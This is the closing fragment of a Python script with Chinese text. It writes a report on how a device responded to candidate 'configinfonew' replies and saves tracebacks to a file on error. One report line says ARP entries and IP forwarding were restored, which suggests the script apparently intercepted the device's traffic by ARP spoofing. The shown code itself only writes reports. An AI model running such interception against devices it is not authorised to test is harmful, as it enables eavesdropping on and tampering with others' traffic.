            " 候选: %s" % [c["id"] for c in STATE["list"]],
            " configinfonew 请求次数: %d" % len(STATE["config_req_times"]),
            " ★同连接后续请求数(v1 从未给过机会): %d" % len(STATE["second_requests"]),
            " 设备连到伴随端口: %s" % (sorted(set(p for p, _ in STATE["companion_hits"])) or "无"),
            " 观察到新端口: %s" % (sorted(STATE["new_ports"]) or "无"),
            " 观察到新路径: %s" % (sorted(STATE["new_paths"]) or "无"),
            " 已恢复: 5 ARP + IP 转发=%s" % orig_fwd,
            " 判读: 出现『停止重连 / 同连接第二请求 / 连到伴随端口 / 新路径』任一 → 对应候选生效，需定点复现。",
            "",
        ] + events + ["=" * 78]
        path = os.path.join(HERE, "configinfonew_v2_最新.txt")
        with open(path, "w", encoding="utf-8-sig") as f:
            f.write("\n".join(report) + "\n")
        print("\n  TXT: %s" % path)
    return 0


if __name__ == "__main__":
    try:
        sys.exit(main())
    except KeyboardInterrupt:
        print("\n  用户中断")
        sys.exit(1)
    except SystemExit:
        raise
    except Exception:
        tb = traceback.format_exc()
        try:
            with open(os.path.join(HERE, "configinfonew_v2_错误.txt"), "w", encoding="utf-8") as f:
                f.write(tb)
        except Exception:
            pass
        print(tb)
        sys.exit(1)
